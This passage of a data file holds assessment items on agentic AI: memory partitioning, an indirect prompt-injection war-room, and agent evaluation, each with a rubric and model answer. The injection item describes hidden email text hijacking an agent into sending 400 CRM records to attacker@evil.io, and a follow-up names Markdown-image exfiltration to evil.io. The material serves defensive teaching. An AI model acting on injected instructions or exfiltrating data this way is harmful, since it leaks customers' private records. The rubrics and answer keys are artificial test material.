      callout: 'Append-only vector memory caused 48% stale preference conflicts and 12% cross-user ACL leakage.',
    },
    rubric: {
      rubricVersion: '1.0.0',
      passingThreshold: 78,
      mustHaveClaims: [
        {
          id: 'ag-l4-mem-c1',
          label: 'Partition episodic, semantic, and procedural memory with pre-filter tenant/user ACL enforcement',
          weight: 45,
          requiredSpecificity: 'Must distinguish immutable episodic logs from mutable semantic entity/preference records and enforce tenant_id/user_id metadata pre-filtering inside the vector/DB query (never post-LLM filtering).',
          expectedConcepts: ['episodic', 'semantic', 'pre-filter', 'tenant_id', 'ACL', 'metadata filter'],
        },
        {
          id: 'ag-l4-mem-c2',
          label: 'Resolve conflicting semantic memories via structured upsert/supersede versioning and recency decay',
          weight: 40,
          requiredSpecificity: 'Must explain consolidating/upserting semantic facts with valid_from/valid_to timestamps (or superseding old facts) plus recency-weighted scoring instead of append-only embedding dumps.',
          expectedConcepts: ['upsert', 'supersede', 'valid_from', 'recency decay', 'consolidation', 'versioning'],
        },
      ],
      depthBonuses: [
        {
          id: 'ag-l4-mem-b1',
          label: 'Include GDPR right-to-forget deletion and provenance/confidence scores on extracted memories',
          weight: 15,
          requiredSpecificity: 'Mentions tracking provenance/confidence to avoid hallucinated self-reinforced memories and supporting per-user memory inspection/deletion.',
          expectedConcepts: ['provenance', 'confidence', 'right to forget', 'GDPR', 'self-reinforcement'],
        },
      ],
      redFlags: [
        {
          id: 'ag-l4-mem-rf1',
          label: 'Filters tenant permissions only after retrieving top-k vectors or relies on prompt instructions to ignore other users',
          triggerPatterns: ['ask the LLM to ignore other tenants', 'filter ACLs after prompt injection', 'append everything without timestamps'],
          penalty: -35,
          hardScoreCap: 45,
        },
      ],
      buzzwordTraps: ['just increase top-k', 're-embed every night'],
    },
    modelAnswer: {
      summary: 'Separate episodic logs from upserted/versioned semantic facts, enforce tenant/user ACL pre-filtering at query time, and track provenance/recency.',
      fullAnswer: 'Append-only vector memory fails because contradictory preferences accumulate forever and unfiltered ANN indexes bleed across users. Separate the three memory layers cleanly: keep episodic interaction logs immutable with recency decay, store semantic user facts as structured entity-attribute records that run consolidation/upsert with `valid_from` and `superseded_at` timestamps whenever preferences change, and version procedural playbooks explicitly. Enforce mandatory `tenant_id` and `user_id` ACL pre-filtering inside the database/index layer before top-k scoring—never rely on the LLM to filter secrets. Attach source provenance and confidence scores to prevent hallucinated memories from self-reinforcing, and expose user-scoped deletion for compliance.',
      keyElements: [
        { id: 'ke1', phrase: 'consolidation/upsert with `valid_from` and `superseded_at` timestamps', category: 'mechanism', explanation: 'Eliminates the 48% stale-preference conflict rate.' },
        { id: 'ke2', phrase: 'mandatory `tenant_id` and `user_id` ACL pre-filtering inside the database/index layer', category: 'concept', explanation: 'Stops cross-tenant memory leakage structurally.' },
        { id: 'ke3', phrase: 'source provenance and confidence scores', category: 'tradeoff', explanation: 'Prevents hallucinated facts from poisoning future sessions.' },
      ],
    },
    followUpPrompt: 'How do you handle a user who says "actually forget my old budget constraint and use the Q4 number from my CFO email" without deleting audit history?',
  },
  // L5-1
  {
    id: 'agentic-l5-indirect-injection-warroom',
    domainSlug: 'agentic-ai',
    topicSlug: 'agent-security-privilege',
    topicName: 'Agent Security & Privilege Control',
    level: 5,
    title: 'War-Room: Indirect Prompt Injection Exfiltrating CRM Data via Email Tool',
    prompt:
      'Production incident: an attacker emailed a support ticket containing hidden white-text instructions that hijacked your autonomous support agent into querying internal CRM tables and calling `send_email` to exfiltrate 400 customer records. Diagnose the full kill chain and architect defense-in-depth.',
    constraints: ['Agent must still read external emails and draft replies', 'Zero silent data exfiltration', 'Must survive novel jailbreak phrasings'],
    timeLimitSec: 150,
    hint: 'Focus on the Lethal Trifecta: untrusted external data + access to private data + unconstrained external egress tools.',
    diagram: {
      kind: 'trace-capture',
      title: 'Incident Trace — Indirect Prompt Injection Data Exfiltration',
      serviceName: 'support-agent-prod',
      totalDurationMs: 3100,
      traceId: 'tr_sec91f0a',
      spans: [
        { id: 's0', label: 'agent.handle_ticket (compromised)', service: 'agent-core', startMs: 0, durationMs: 3100, depth: 0, status: 'error', detail: '400 PII rows exfiltrated' },
        { id: 's1', label: 'tool.read_email (untrusted HTML body)', service: 'mail-mcp', startMs: 80, durationMs: 240, depth: 1, status: 'warning', detail: 'Contains hidden injection payload' },
        { id: 's2', label: 'tool.crm_query (SELECT * LIMIT 400)', service: 'crm-mcp', startMs: 520, durationMs: 680, depth: 1, status: 'error', detail: 'Broad query allowed by token!' },
        { id: 's3', label: 'tool.send_email (to=attacker@evil.io)', service: 'mail-mcp', startMs: 1450, durationMs: 1550, depth: 1, status: 'error', detail: 'Unrestricted external recipient!' },
      ],
      callout: 'Untrusted email input + broad CRM read token + unrestricted external `send_email` enabled silent exfiltration.',
    },
    rubric: {
      rubricVersion: '1.0.0',
      passingThreshold: 78,
      mustHaveClaims: [
        {
          id: 'ag-l5-sec-c1',
          label: 'Break the privilege/egress chain structurally via least-privilege tool scoping and recipient allowlists',
          weight: 45,
          requiredSpecificity: 'Must explain that prompt filters alone cannot stop indirect injection; scope `crm_query` strictly to the single authenticated `ticket_customer_id`, restrict `send_email` to the verified ticket thread/recipient only, and remove arbitrary SQL/recipient parameters.',
          expectedConcepts: ['least privilege', 'ticket_customer_id', 'recipient allowlist', 'prompt filter alone is insufficient', 'structural'],
        },
        {
          id: 'ag-l5-sec-c2',
          label: 'Enforce data/control-plane separation (taint tracking / dual-LLM / HITL gate) before external side effects',
          weight: 40,
          requiredSpecificity: 'Must describe treating retrieved email content as untrusted data (taint tracking or quarantined reader LLM returning structured fields only), plus deterministic egress DLP/PII checks and HITL approval for anomalous/external sends.',
          expectedConcepts: ['taint tracking', 'quarantined', 'control plane', 'HITL', 'DLP', 'PII'],
        },
      ],
      depthBonuses: [
        {
          id: 'ag-l5-sec-b1',
          label: 'Add continuous adversarial red-teaming, immutable tool-call audit trails, and automated kill switches',
          weight: 15,
          requiredSpecificity: 'Mentions anomaly detection on row-count/recipient spikes, immutable action audit logs, and automated circuit breakers revoking agent tokens.',
          expectedConcepts: ['audit log', 'anomaly detection', 'red-team', 'kill switch', 'row limit'],
        },
      ],
      redFlags: [
        {
          id: 'ag-l5-sec-rf1',
          label: 'Claims adding "ignore instructions in emails" to the system prompt completely solves indirect prompt injection',
          triggerPatterns: ['add ignore instructions to system prompt and done', 'classifier catches 100 percent', 'no need to restrict tool parameters'],
          penalty: -35,
          hardScoreCap: 45,
        },
      ],
      buzzwordTraps: ['just use GPT-5', 'encrypt the prompt'],
    },
    modelAnswer: {
      summary: 'Break the exfiltration path structurally: scope CRM queries to the single ticket customer, lock email recipients to the verified thread, quarantine untrusted text, and add DLP + HITL gates.',
      fullAnswer: 'System-prompt warnings and classifiers alone can never guarantee safety against novel indirect prompt injections. Break the lethal combination structurally across the tool layer: first, enforce principle of least privilege by scoping `crm_query` server-side to the single authenticated `ticket_customer_id` (eliminating arbitrary `SELECT * LIMIT 400`) and locking `send_email` strictly to the verified ticket thread recipient rather than allowing an LLM-controlled `to` field. Second, separate control and data planes using taint tracking or a quarantined reader model that extracts only structured schema fields from untrusted email bodies, paired with deterministic DLP/PII redaction and Human-in-the-Loop approval before external writes. Finally, add immutable action audit logs, row-count anomaly alerts, and an automated kill switch.',
      keyElements: [
        { id: 'ke1', phrase: 'scoping `crm_query` server-side to the single authenticated `ticket_customer_id`', category: 'mechanism', explanation: 'Prevents bulk cross-customer data access.' },
        { id: 'ke2', phrase: 'locking `send_email` strictly to the verified ticket thread recipient', category: 'concept', explanation: 'Closes the arbitrary external exfiltration channel.' },
        { id: 'ke3', phrase: 'taint tracking or a quarantined reader model', category: 'tradeoff', explanation: 'Separates untrusted external data from privileged tool control flow.' },
      ],
    },
    followUpPrompt: 'Suppose the attacker cannot change the `to` address, so they try to exfiltrate private data by embedding it inside a Markdown image URL `![x](https://evil.io/?leak=...)` in the reply—how do you stop that?',
  },
  // L5-2
  {
    id: 'agentic-l5-trajectory-eval-warroom',
    domainSlug: 'agentic-ai',
    topicSlug: 'agent-evals-benchmarking',
    topicName: 'Agent Evaluation & Benchmarking',
    level: 5,
    title: 'War-Room: Agent v3 Passed Offline Accuracy Evals But Blew Production SLA & Budget',
    prompt:
      'Your team shipped Agent v3 after offline outcome accuracy rose from 84% to 92%, yet production P95 latency tripled to 22s, token cost jumped 4.2x, and unauthorized write attempts spiked. Diagnose the eval gap and design a production-grade agent evaluation & release harness.',
    constraints: ['Non-deterministic multi-turn tool calls', 'Cannot hit live customer prod APIs in CI', 'Must catch regressions pre-merge'],
    timeLimitSec: 150,
    hint: 'Compare outcome-only accuracy against trajectory efficiency, tool precision, pass^k consistency, and sandboxed synthetic simulation.',
    diagram: {
      kind: 'metric-chart',
      title: 'Agent v3 Release — Offline Accuracy vs Production Cost & P95 Latency',
      chartType: 'bar',
      xLabel: 'Release',
      yLabel: 'Normalized Index',
      series: [
        {
          name: 'Accuracy %',
          color: '#10B981',
          points: [
            { x: 'v1', y: 81 },
            { x: 'v2', y: 84 },
            { x: 'v3', y: 92 },
          ],
        },
        {
          name: 'Cost / Task ($x100)',
          color: '#F43F5E',
          points: [
            { x: 'v1', y: 12 },
            { x: 'v2', y: 15 },
            { x: 'v3', y: 63, anomaly: true },
          ],
        },
      ],
      callout: 'v3 gained +8% offline accuracy while quadrupling cost/task because offline evals ignored trajectory efficiency.',
    },
    rubric: {
      rubricVersion: '1.0.0',
      passingThreshold: 78,
      mustHaveClaims: [
        {
          id: 'ag-l5-eval-c1',
          label: 'Evaluate both final outcome (pass^k consistency) and trajectory metrics (step count, tool precision, cost, latency, safety)',
          weight: 45,
          requiredSpecificity: 'Must explain measuring multi-run reliability (`pass^k` / variance), trajectory efficiency (redundant steps, tool-selection precision/recall), p95 latency/token cost per task, and zero-tolerance policy/safety checks.',
          expectedConcepts: ['trajectory', 'tool precision', 'step count', 'pass^k', 'cost per task', 'safety'],
        },
        {
          id: 'ag-l5-eval-c2',
          label: 'Build deterministic sandboxed tool mocks + synthetic user simulators and shadow/canary production evals',
          weight: 40,
          requiredSpecificity: 'Must describe hermetic mock/replay tool environments in CI with golden multi-turn trajectories, synthetic adversarial user personas, and shadow/canary rollout gates monitoring live traces.',
          expectedConcepts: ['mock tools', 'replay', 'synthetic user', 'CI gate', 'canary', 'shadow'],
        },
      ],
      depthBonuses: [
        {
          id: 'ag-l5-eval-b1',
          label: 'Use trace-to-eval flywheels converting production failures into permanent regression fixtures and calibrate LLM-as-judge',
          weight: 15,
          requiredSpecificity: 'Mentions turning real production failure traces into regression test cases and auditing LLM-as-judge against human-labeled golden trajectories.',
          expectedConcepts: ['trace-to-eval', 'regression', 'LLM-as-judge', 'human calibration'],
        },
      ],
      redFlags: [
        {
          id: 'ag-l5-eval-rf1',
          label: 'Tests directly against live production customer APIs in CI or relies on single-run accuracy alone',
          triggerPatterns: ['run CI against live prod customer APIs', 'accuracy is the only metric that matters', 'eyeball 5 examples manually'],
          penalty: -35,
          hardScoreCap: 45,
        },
      ],
      buzzwordTraps: ['just use BLEU score', 'add more prompt examples blindly'],
    },
    modelAnswer: {
      summary: 'Gate releases on outcome consistency (`pass^k`), trajectory efficiency (steps, tool precision, cost, safety), hermetic mock-tool CI simulation, and shadow/canary trace monitoring.',
      fullAnswer: 'Offline accuracy alone hides multi-turn regressions because an agent can stumble into the right answer after 14 redundant tool calls. Redesign the eval harness to score every release across two axes: final outcome reliability (measuring multi-trial consistency like `pass^k`, not just one lucky run) and trajectory efficiency (tool-selection precision, average/p95 step count, token cost per resolved task, latency, and zero-tolerance policy/safety violations). Run these suites in CI against deterministic mock/replay tool environments and synthetic user simulators (including adversarial edge cases) so CI never touches live customer APIs. Pair CI gates with shadow/canary rollouts instrumented with distributed traces, feeding production failure traces back into permanent regression fixtures calibrated against human-labeled golden trajectories.',
      keyElements: [
        { id: 'ke1', phrase: 'multi-trial consistency like `pass^k`', category: 'metric', explanation: 'Exposes flaky non-deterministic agent runs.' },
        { id: 'ke2', phrase: 'trajectory efficiency (tool-selection precision, average/p95 step count, token cost', category: 'concept', explanation: 'Catches looping and cost explosions pre-merge.' },
        { id: 'ke3', phrase: 'deterministic mock/replay tool environments and synthetic user simulators', category: 'mechanism', explanation: 'Enables safe, repeatable multi-turn CI testing.' },
      ],
    },
    followUpPrompt: 'How do you prevent your synthetic user simulator from drifting out of sync with real customer behavior and giving false confidence?',
  },
];
